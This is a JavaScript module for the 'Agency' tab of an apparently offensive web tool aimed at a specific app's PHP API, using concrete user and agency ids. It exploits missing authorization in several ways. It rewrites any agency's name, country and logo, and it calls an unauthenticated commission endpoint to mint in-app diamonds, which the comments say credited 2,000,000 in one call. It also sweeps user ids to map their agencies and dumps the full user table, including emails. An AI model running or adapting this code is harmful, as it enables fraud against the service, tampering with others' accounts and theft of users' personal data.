/* ============================================================
   Agency tab — agency.php / agency_manager.php
   Verified: update is unauthenticated (rename/country/logo of any agency);
   delete / remove_member require staff (403). get_all_users leaks the user table.
   ============================================================ */

function agView() {
  return `
  <div class="view" id="view_agency">
    <h2>Agency management</h2>
    <p class="sub"><code>agency_manager.php</code> mixes guarded and unguarded actions. <b>update</b> needs no staff role;
    <b>delete</b> / <b>remove_member</b> return <code>403 Staff role required</code>; there is no self "leave" action at all.</p>

    <div class="cards">
      <div class="card">
        <h3><span class="card-title-left">Read agency</span> <span class="chip info">static token</span></h3>
        <div class="row">
          <div><label>user_id</label><input id="ag_uid" value="90099450"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="agRead()">Read my agency</button>
          <button class="secondary" onclick="agMembers()">Members</button>
        </div>
        ${outH('ag_read')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Find agency id by user_id</span> <span class="chip accent">lookup</span></h3>
        <p class="desc">Resolves a user to their agency using <code>agency.php</code>. One id, or a comma-separated list for a quick sweep.</p>
        <div class="row">
          <div><label>user_id (or 90099450,70036713)</label><input id="ag_find_uid" value="90099450"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="agFindOne()">Find agency</button>
          <button class="secondary" onclick="agFindBulk()">Lookup all (comma list)</button>
        </div>
        ${outH('ag_find')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Agent commission — diamond payout</span> <span class="chip err">NO AUTH · MINTS</span></h3>
        <p class="desc"><code>action=collect_agent_commission</code> credits the agency owner's diamond balance without any staff
        role or owner session. Verified: one call credited <b>2,000,000 diamonds</b> and wrote a row to
        <code>agency_commission_collections</code>. Diamonds can then be exchanged 2:1 to gold.</p>
        <div class="usage" style="font-size:12px;">
          <b>How to use</b><br>
          1. <b>Read agency</b> above (fills agency_id and user_id).<br>
          2. <b>Preview commission</b> — read-only; shows host_diamonds / commission / would-credit.<br>
          3. <b>Collect commission</b> — actually credits the diamonds (asks for confirmation, shows before/after balance).
        </div>
        <div class="row">
          <div><label>agency_id</label><input id="cm_agency" value="1141"></div>
          <div><label>owner user_id</label><input id="cm_user" value="90099450"></div>
          <div><label>admin_id (decoration)</label><input id="cm_admin" value="1"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="agCommissionPreview()">Preview commission</button>
          <button class="danger" onclick="agCommissionCollect()">Collect commission</button>
          <button class="secondary" onclick="agBalance()">Show balance</button>
        </div>
        ${outH('ag_cm')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Update agency</span> <span class="chip err">no staff check</span></h3>
        <p class="desc">Requires <code>agency_id</code>, <code>agency_name</code>, <code>user_id</code>. Optional: <code>country</code>, <code>logo_url</code>.
        <code>status</code>/<code>is_active</code> are accepted but silently ignored (no such columns).</p>
        <div class="row">
          <div><label>agency_id</label><input id="ag_id" value="1141"></div>
          <div><label>agency_name</label><input id="ag_name" value="Lafanga"></div>
          <div><label>owner user_id</label><input id="ag_owner" value="90099450"></div>
        </div>
        <div class="row">
          <div><label>country</label><input id="ag_country" value="Pakistan"></div>
          <div><label>logo_url</label><input id="ag_logo" value=""></div>
        </div>
        <button class="danger" onclick="agUpdate()">Update agency</button>
        ${outH('ag_upd')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Try delete / remove member</span> <span class="chip warn">staff gate</span></h3>
        <p class="desc">Both are expected to answer <b>403 Staff role required</b> — this is the proof that removal
        cannot be done without staff. That is also why an owner cannot leave their own agency.</p>
        <div class="row">
          <div><label>agency_id</label><input id="ag_del_id" value="1141"></div>
          <div><label>member user_id</label><input id="ag_del_uid" value="90099450"></div>
          <div><label>admin_id (try 1)</label><input id="ag_admin" value="1"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="agDelete()">Try delete agency</button>
          <button class="secondary" onclick="agRemoveMember()">Try remove member</button>
        </div>
        ${outH('ag_del')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">User leak in same API</span> <span class="chip err">no auth needed</span></h3>
        <p class="desc"><code>action=get_all_users</code> returns thousands of users (id, username, email, country)
        without any staff role. The list is truncated in the view.</p>
        <div class="row"><div><label>agency_id (param)</label><input id="ag_leak_id" value="1141"></div></div>
        <button class="secondary" onclick="agLeakUsers()">Fetch user list</button>
        ${outH('ag_leak')}
      </div>
    </div>
  </div>`;
}

function agMount() {
  if (document.getElementById('view_agency')) return;
  const bar = document.getElementById('tabbar');
  const views = document.getElementById('views');
  if (!bar || !views || !document.getElementById('view_sql')) return;
  views.insertAdjacentHTML('beforeend', agView());
  const b = document.createElement('button');
  b.className = 'tab';
  b.dataset.tab = 'agency';
  b.textContent = '🏷️ Agency';
  b.onclick = () => switchTab('agency');
  bar.appendChild(b);
}

function agOut(id, res, note) {
  renderApiResponse(id, res, { note: note || '' });
}

async function agCall(path, body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ path, method: 'POST', auth: 'static', body }),
  });
  const raw = await r.text();
  let parsed = raw; try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function agRead() {
  const uid = (document.getElementById('ag_uid') || {}).value || '';
  const res = await agResolveInternal(uid);
  const r = await agCall('agency.php', 'user_id=' + encodeURIComponent(res.internal));
  if (r.body && r.body.agency) {
    const a = r.body.agency;
    const set = (id, v) => { const el = document.getElementById(id); if (el) el.value = v; };
    set('ag_id', a.id); set('ag_name', a.agency_name || ''); set('ag_owner', a.user_id || '');
    set('ag_country', a.country || ''); set('ag_del_id', a.id); set('ag_leak_id', a.id);
    set('cm_agency', a.id); set('cm_user', uid);
  }
  agOut('ag_read', r, r.body && r.body.agency ? r.body.agency.agency_name + ' · #' + r.body.agency.id : '');
}

async function agMembers() {
  const id = (document.getElementById('ag_id') || {}).value || '';
  agOut('ag_read', await agCall('agency_manager.php', 'action=get_members&agency_id=' + encodeURIComponent(id)), 'members');
}

async function agUpdate() {
  const body = [
    'action=update',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_id') || {}).value || ''),
    'agency_name=' + encodeURIComponent((document.getElementById('ag_name') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_owner') || {}).value || ''),
    'country=' + encodeURIComponent((document.getElementById('ag_country') || {}).value || ''),
    'logo_url=' + encodeURIComponent((document.getElementById('ag_logo') || {}).value || ''),
  ].join('&');
  agOut('ag_upd', await agCall('agency_manager.php', body), 'update (no staff role)');
}

async function agResolveInternal(uid) {
  // unique_user_id (e.g. 90099450) -> internal users.id, because agency.php matches the internal id
  try {
    const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
      body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
    const raw = await r.text();
    const d = JSON.parse(raw);
    if (d && d.user) return { internal: d.user.id, unique: d.user.unique_user_id, user: d.user };
  } catch (e) {}
  return { internal: uid, unique: uid, user: null };
}

async function agLookup(uid) {
  const res = await agResolveInternal(uid);
  const r = await agCall('agency.php', 'user_id=' + encodeURIComponent(res.internal));
  return { uid, internal: res.internal, agency: (r.body && r.body.agency) || null, raw: r.raw, status: r.status };
}

function agAgencyRow(x) {
  if (!x.agency) {
    const noAgency = /Missing agency_name|new record/i.test(x.raw || '');
    return '<tr><td>' + esc(x.uid) + (x.internal && String(x.internal) !== String(x.uid) ? ' <span class="chip info">int ' + esc(x.internal) + '</span>' : '') +
      '</td><td colspan="6"><span class="chip info">no agency</span> ' +
      (noAgency ? '<span class="desc">user has no agency on this domain</span>' : esc((x.raw || '').slice(0, 120))) + '</td></tr>';
  }
  const a = x.agency;
  return '<tr><td>' + esc(x.uid) + (x.internal && String(x.internal) !== String(x.uid) ? ' <span class="chip info">int ' + esc(x.internal) + '</span>' : '') + '</td><td><b>' + esc(a.id) + '</b></td><td>' + esc(a.agency_name || '') +
    '</td><td>' + esc(a.agency_code || '') + '</td><td>' + esc(a.country || '') + '</td><td>' +
    esc(a.created_by_admin_id || '') + ' (' + esc(a.created_by_role || '') + ')</td><td>' + esc(a.created_at || '') + '</td></tr>';
}

async function agFindOne() {
  const uid = (document.getElementById('ag_find_uid') || {}).value || '';
  agOut('ag_find', { status: 200, raw: 'Looking up ' + uid + '…', body: null });
  const x = await agLookup(uid.trim());
  if (x.agency) {
    const set = (id, v) => { const el = document.getElementById(id); if (el) el.value = v; };
    set('ag_id', x.agency.id); set('ag_name', x.agency.agency_name || ''); set('ag_owner', x.agency.user_id || '');
    set('ag_country', x.agency.country || ''); set('ag_del_id', x.agency.id);
    set('cm_agency', x.agency.id); set('cm_user', uid);
  }
  const el = document.getElementById('out_ag_find');
  el.innerHTML = '<div class="status ' + (x.agency ? 'ok' : 'warn') + '"><span class="dot"></span>HTTP ' + x.status +
    (x.agency ? ' — agency ' + esc(x.agency.id) : ' — no agency') + '</div>' +
    '<table class="table"><thead><tr><th>user_id</th><th>agency_id</th><th>name</th><th>code</th><th>country</th><th>created by</th><th>created</th></tr></thead><tbody>' +
    agAgencyRow(x) + '</tbody></table>';
}

async function agFindBulk() {
  const raw = (document.getElementById('ag_find_uid') || {}).value || '';
  const ids = raw.split(/[,\s]+/).map(s => s.trim()).filter(Boolean).slice(0, 25);
  if (!ids.length) { agOut('ag_find', { status: 400, raw: 'Enter at least one user_id', body: null }); return; }
  const el = document.getElementById('out_ag_find');
  el.innerHTML = '<div class="status info"><span class="dot"></span>Looking up ' + ids.length + ' users…</div>';
  const rows = [];
  for (const uid of ids) {
    const x = await agLookup(uid);
    rows.push(agAgencyRow(x));
  }
  el.innerHTML = '<div class="status ok"><span class="dot"></span>' + ids.length + ' user(s) resolved</div>' +
    '<table class="table"><thead><tr><th>user_id</th><th>agency_id</th><th>name</th><th>code</th><th>country</th><th>created by</th><th>created</th></tr></thead><tbody>' +
    rows.join('') + '</tbody></table>';
}

async function agBalanceOf(uid) {
  const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
    body: JSON.stringify({ path:'User_Coins_Balance_API.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'none' }) });
  const raw = await r.text();
  let d = {}; try { d = JSON.parse(raw); } catch (e) {}
  return d.data || {};
}

async function agBalance() {
  const uid = (document.getElementById('cm_user') || {}).value || '';
  const d = await agBalanceOf(uid);
  agOut('ag_cm', { status: 200, raw: JSON.stringify(d, null, 2), body: d }, 'gold ' + (d.gold_coins ?? '?') + ' / diamonds ' + (d.diamond_coins ?? '?'));
}

async function agCommissionPreview() {
  const entered = (document.getElementById('cm_user') || {}).value || '';
  const res = await agResolveInternal(entered);
  const body = [
    'action=preview_agent_commission',
    'agency_id=' + encodeURIComponent((document.getElementById('cm_agency') || {}).value || ''),
    'user_id=' + encodeURIComponent(res.internal),
    'admin_id=' + encodeURIComponent((document.getElementById('cm_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_cm', await agCall('agency_manager.php', body), 'preview (read-only)');
}

async function agCommissionCollect() {
  const uid = (document.getElementById('cm_user') || {}).value || '';
  if (!confirm('This really credits agent commission diamonds to user ' + uid + '. Continue?')) return;
  const res = await agResolveInternal(uid);
  const before = await agBalanceOf(uid);
  const body = [
    'action=collect_agent_commission',
    'agency_id=' + encodeURIComponent((document.getElementById('cm_agency') || {}).value || ''),
    'user_id=' + encodeURIComponent(res.internal),
    'admin_id=' + encodeURIComponent((document.getElementById('cm_admin') || {}).value || ''),
  ].join('&');
  const r = await agCall('agency_manager.php', body);
  const after = await agBalanceOf(uid);
  const dg = (Number(after.gold_coins) || 0) - (Number(before.gold_coins) || 0);
  const dd = (Number(after.diamond_coins) || 0) - (Number(before.diamond_coins) || 0);
  agOut('ag_cm', r, 'collected — diamonds ' + (before.diamond_coins ?? '?') + ' → ' + (after.diamond_coins ?? '?') + ' (Δ ' + dd + '), gold Δ ' + dg);
}

async function agDelete() {
  const body = [
    'action=delete',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_del_id') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_del_uid') || {}).value || ''),
    'admin_id=' + encodeURIComponent((document.getElementById('ag_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_del', await agCall('agency_manager.php', body), 'delete (expect 403)');
}

async function agRemoveMember() {
  const body = [
    'action=remove_member',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_del_id') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_del_uid') || {}).value || ''),
    'admin_id=' + encodeURIComponent((document.getElementById('ag_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_del', await agCall('agency_manager.php', body), 'remove_member (expect 403)');
}

async function agLeakUsers() {
  const id = (document.getElementById('ag_leak_id') || {}).value || '';
  const r = await agCall('agency_manager.php', 'action=get_all_users&agency_id=' + encodeURIComponent(id));
  const total = r.body && r.body.data ? r.body.data.total_users : null;
  agOut('ag_leak', r, total !== null ? total + ' users returned' : '');
}

(function () {
  let ticks = 0;
  const t = setInterval(() => {
    try { if (document.getElementById('view_sql')) agMount(); } catch (e) {}
    if (++ticks > 100) clearInterval(t);
  }, 150);
})();
